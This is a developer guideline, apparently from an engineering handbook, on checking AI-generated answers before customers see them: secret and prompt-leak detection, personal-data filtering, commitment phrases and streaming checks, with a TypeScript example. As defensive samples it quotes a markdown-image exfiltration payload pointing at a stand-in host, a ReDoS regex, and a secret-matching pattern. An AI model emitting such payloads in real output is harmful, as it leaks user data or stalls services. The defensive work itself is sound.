# Output guardrails before anyone sees it

- **Situation:** "check the AI's answer before it reaches the customer", "the bot promised a refund", "it printed part of its instructions", "it showed another customer's phone", "block bad answers", guardrails, "the answer leaked a key", streaming answers that must still be checked.
- **Skip when:** the output is only a draft a person edits and sends as their own, with nothing rendered as HTML. Fact checks (numbers, ids, dates, contact details): `ai/hallucination-guards.md`; markdown and tool authority: `ai/prompt-injection.md`; moderation of user content: `ai/moderation.md`.
- **Decision:** every generated output passes one `GuardOutput` pipeline in code, per feature, before it is shown, stored as final or sent: cheap deterministic checks in a fixed order (stop reason and schema, rendering sanitisation, secrets and prompt leaks, other people's personal data, facts, commitments the business did not authorise, language and length), each failure mapped to one action (`Strip`, `Regenerate` once, `Block` with a fallback, `Review`); streamed answers are checked sentence by sentence before each sentence is forwarded. Check lists, actions and codes are defaults when the project has none; the owner's policy list wins; fail-closed for customer-facing sends, tenant-scoped configuration and no output text in logs are absolute.

## Levels

| Level | Pick when (this topic's own triggers, on top of `INDEX.md`) |
|---|---|
| Minimum | Any model output shown to someone: one pipeline, sanitised rendering, secret and leak check, personal-data check, fallback text |
| Standard | Customer-facing answers or messages sent in the business's name: commitment policy, sentence-level streaming guard, block metrics |
| Advanced | Regulated or high-volume: sampled model-based checks, per-tenant policies versioned with evals, guard precision from reviews |

## Rules

### Minimum — always, never cut

- One entry point, `GuardOutput(Feature, Output, Ctx)`, called by the adapter's callers before display, storage as final, or sending; no feature renders raw model text.
- Order (cheapest and most severe first): `stop_reason` and schema (`ai/structured-output.md`) → sanitise markdown and links (`SafeMarkdown` of `ai/prompt-injection.md`) → secrets and prompt leaks → personal data → facts (`ai/hallucination-guards.md`) → policy → language and length (`ai/arabic-text.md`).
- Secrets and leaks: a canary string placed in the system prompt, key-shaped strings (`sk-`, `AKIA`, `-----BEGIN`, `eyJ` JWT prefixes), connection strings and internal host names → `Block`, security alert; the fallback text is shown.
- Personal data: phones (`NormalizePhone`), emails and national ids in the output must belong to the requester or appear in this call's inputs; anything else → `Strip` for internal drafts, `Block` for customer-facing output (`ai/pii-redaction.md`).
- Each check returns pass or a reason code; the action per `(Feature, Check)` comes from a table in code, not from the model.
- `Regenerate` happens at most once per output, naming the failed check (not the guard's internals); a second failure takes the `Block` or `Review` action.
- A guard that errors or times out fails closed for anything sent to customers (fallback text, `Degraded`), and shows a warning on internal drafts.
- Log feature, check, action and a hash of the output, never the text (`ai/llm-calls.md`).

### Standard — adds

- Commitments: a per-tenant list of phrases the bot may not say on its own (refund, compensation, discount, guaranteed delivery date, legal or medical advice), in Arabic, Egyptian dialect, Franco and English, matched after `NameKeyV2` folding; a hit replaces the sentence with the handoff text and opens a review item (`ai/human-review-queue.md`).
- Tenant phrase lists are plain phrases, never tenant-supplied regular expressions (`security/regex-dos.md`); compiled once per config version.
- Streaming: the server buffers to the end of each sentence (`.` followed by a space, so `11.6` and `1,200.00` stay whole; `؟`, `?`, `!`, newline, or the last space before 300 characters, so a phone or key is never split across two checks), runs the deterministic checks on it, then forwards it; a failing sentence ends the stream with the fallback sentence and an `error`-free `done` flagged `Guarded` (`ai/streaming-ui.md`).
- Features with `Block` on facts (quotes, order confirmations) are not streamed: the whole answer is checked first.
- Block and regenerate rates per feature and check are metrics; a rise after a prompt or model change fails the rollout gate (`ai/ai-rollout-flags.md`).

### Advanced — adds

- A small-model check (toxicity, off-policy advice) on a sample or on high-risk features only, through structured output; it adds signal, never replaces the deterministic checks.
- Policies versioned per tenant and run through the eval set on change (`ai/evals.md`).
- Guard precision measured from reviewer outcomes; a check that blocks correct answers is fixed, not silenced.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Output contains the system prompt's canary string | `Block`, security alert with the feature and conversation id; the user sees the fallback text |
| Output contains `sk-ant-…` or `postgres://user:…@` | `Block`; the text is never stored as the final answer or logged |
| Bot writes "هرجعلك فلوسك النهارده" (I'll refund you today) | Commitment hit after folding; sentence replaced by "a team member will confirm this", review item opened |
| Third streamed sentence contains another customer's phone | Sentence buffer catches it before forwarding; stream ends with the fallback sentence; the first two sentences stay |
| Answer includes the requester's own phone from their profile | Belongs to the requester and is in the inputs → passes |
| Markdown image `![](https://evil.test/?d=…)` | Removed by `SafeMarkdown` before any other check sees it |
| Answer of 20,000 characters where the screen allows 1,500 | One regeneration with the limit; still long → cut at the last sentence boundary under the limit, flagged |
| Tenant admin saves a "phrase" `(a+)+$` | Stored as a literal phrase; no regular expression is compiled from tenant input |
| Guard's moderation call times out on a customer-facing reply | Fails closed: fallback text and handoff; the reply is not sent unchecked |
| Data at 100×: 50 answers per second | Deterministic checks run in microseconds per sentence on precompiled matchers; model checks sampled; no extra round-trip for most answers |
| Twice / parallel: two workers regenerate the same answer | The message row's `RegenerateCount` is incremented with a conditional update (`WHERE "RegenerateCount" = 0`); one regeneration |
| Policy list of tenant A applied to tenant B's bot | Policies loaded by the session's tenant id; a test with two tenants and different lists proves it |

## Example — Standard, Bun + Hono + Drizzle

```ts
type TAction = "Pass" | "Strip" | "Regenerate" | "Block" | "Review"
type TGuardCtx = { TenantId: string; Feature: string; Inputs: string[]; RequesterContacts: Set<string>; Policy: TPolicy; CustomerFacing: boolean }

const SecretPattern = /\b(sk-[A-Za-z0-9_-]{16,}|AKIA[0-9A-Z]{16}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})|-----BEGIN [A-Z ]+-----|\b[a-z]+:\/\/[^\s:@\/]+:[^\s@\/]+@/

export function GuardText(Text: string, Ctx: TGuardCtx): { Action: TAction; Reasons: string[]; Text: string } {
  const Reasons: string[] = []
  if (Text.includes(Env.PromptCanary) || SecretPattern.test(Text)) return { Action: "Block", Reasons: ["SECRET_OR_PROMPT_LEAK"], Text: "" }
  const Foreign = ExtractContacts(Text).filter((C) => !Ctx.RequesterContacts.has(C) && !Ctx.Inputs.some((I) => ExtractContacts(I).includes(C)))
  if (Foreign.length) {
    if (Ctx.CustomerFacing) return { Action: "Block", Reasons: ["FOREIGN_PERSONAL_DATA"], Text: "" }
    Reasons.push("FOREIGN_PERSONAL_DATA_STRIPPED")
    Text = Foreign.reduce((T, C) => T.replaceAll(C, "[removed]"), Text)
  }
  if (UnknownNumbers(Text, Ctx.Inputs).length) return { Action: "Regenerate", Reasons: [...Reasons, "UNSUPPORTED_NUMBER"], Text }
  if (Ctx.Policy.Commitments.some((P) => NameKeyV2(Text).includes(P))) return { Action: "Review", Reasons: [...Reasons, "COMMITMENT"], Text }
  return { Action: Reasons.length ? "Strip" : "Pass", Reasons, Text }
}

export async function* GuardStream(Deltas: AsyncIterable<string>, Ctx: TGuardCtx) {
  let Buffer = ""
  for await (const D of Deltas) {
    Buffer += D
    let Cut = SentenceEnd(Buffer)
    while (Cut > 0) {
      const Sentence = Buffer.slice(0, Cut)
      Buffer = Buffer.slice(Cut)
      const R = GuardText(SafeMarkdown(Sentence), Ctx)
      if (R.Action === "Pass" || R.Action === "Strip") yield R.Text
      else { yield Ctx.Policy.FallbackSentence; return { Guarded: true, Reasons: R.Reasons } }
      Cut = SentenceEnd(Buffer)
    }
  }
  if (Buffer) {
    const R = GuardText(SafeMarkdown(Buffer), Ctx)
    yield R.Action === "Pass" || R.Action === "Strip" ? R.Text : Ctx.Policy.FallbackSentence
  }
  return { Guarded: false, Reasons: [] }
}
```

`UnknownNumbers` (`ai/arabic-text.md`) skips numbers under three digits, so small percentages and counts pass it; replies that state such figures as facts need the every-number check of `ai/report-narratives.md`. `Policy.Commitments` holds phrases already folded with `NameKeyV2`; `ExtractContacts` returns normalised phones and lower-cased emails; `SentenceEnd` returns the index after the first sentence terminator, or after the last space within the first 300 characters when there is none, else 0; a 300-character run with no space is held until the end and checked whole. In a stream, `Regenerate` cannot run mid-answer, so it acts as `Block` there. `UnknownNumbers` is the shared fact check; `ai/hallucination-guards.md` holds its full rules.

Other stacks: the same ordered pipeline as plain functions; guardrail libraries may supply checks, but the action table and fail-closed rule stay in our code.

## Verify

- [ ] `[M]` A mocked answer containing the canary is never shown or stored as final, and an alert fires.
- [ ] `[M]` Another customer's phone in a customer-facing answer is blocked; the requester's own phone passes.
- [ ] `[M]` Log lines for a blocked answer contain the reason code and a hash, not the text.
- [ ] `[S]` A streamed answer whose third sentence fails shows two sentences plus the fallback.
- [ ] `[S]` "هرجعلك فلوسك" in a support reply opens a review item.
- [ ] `[A]` Guard precision per check is reported from reviewer decisions.

## Pitfalls

- **Checking only after the full stream was shown** → the customer already read the leak → sentence buffer.
- **Each feature with its own ad-hoc checks** → gaps and drift → one pipeline, per-feature action table.
- **Guard failure treated as "pass"** → unchecked replies during an outage → fail closed for customer-facing sends.
- **Tenant regex in the policy editor** → ReDoS on every answer → literal phrases.

## Related

`ai/hallucination-guards.md` · `ai/prompt-injection.md` · `ai/pii-redaction.md` · `ai/arabic-text.md` · `ai/streaming-ui.md` · `ai/human-review-queue.md` · `ai/moderation.md` · `security/regex-dos.md` · `security/secrets.md`
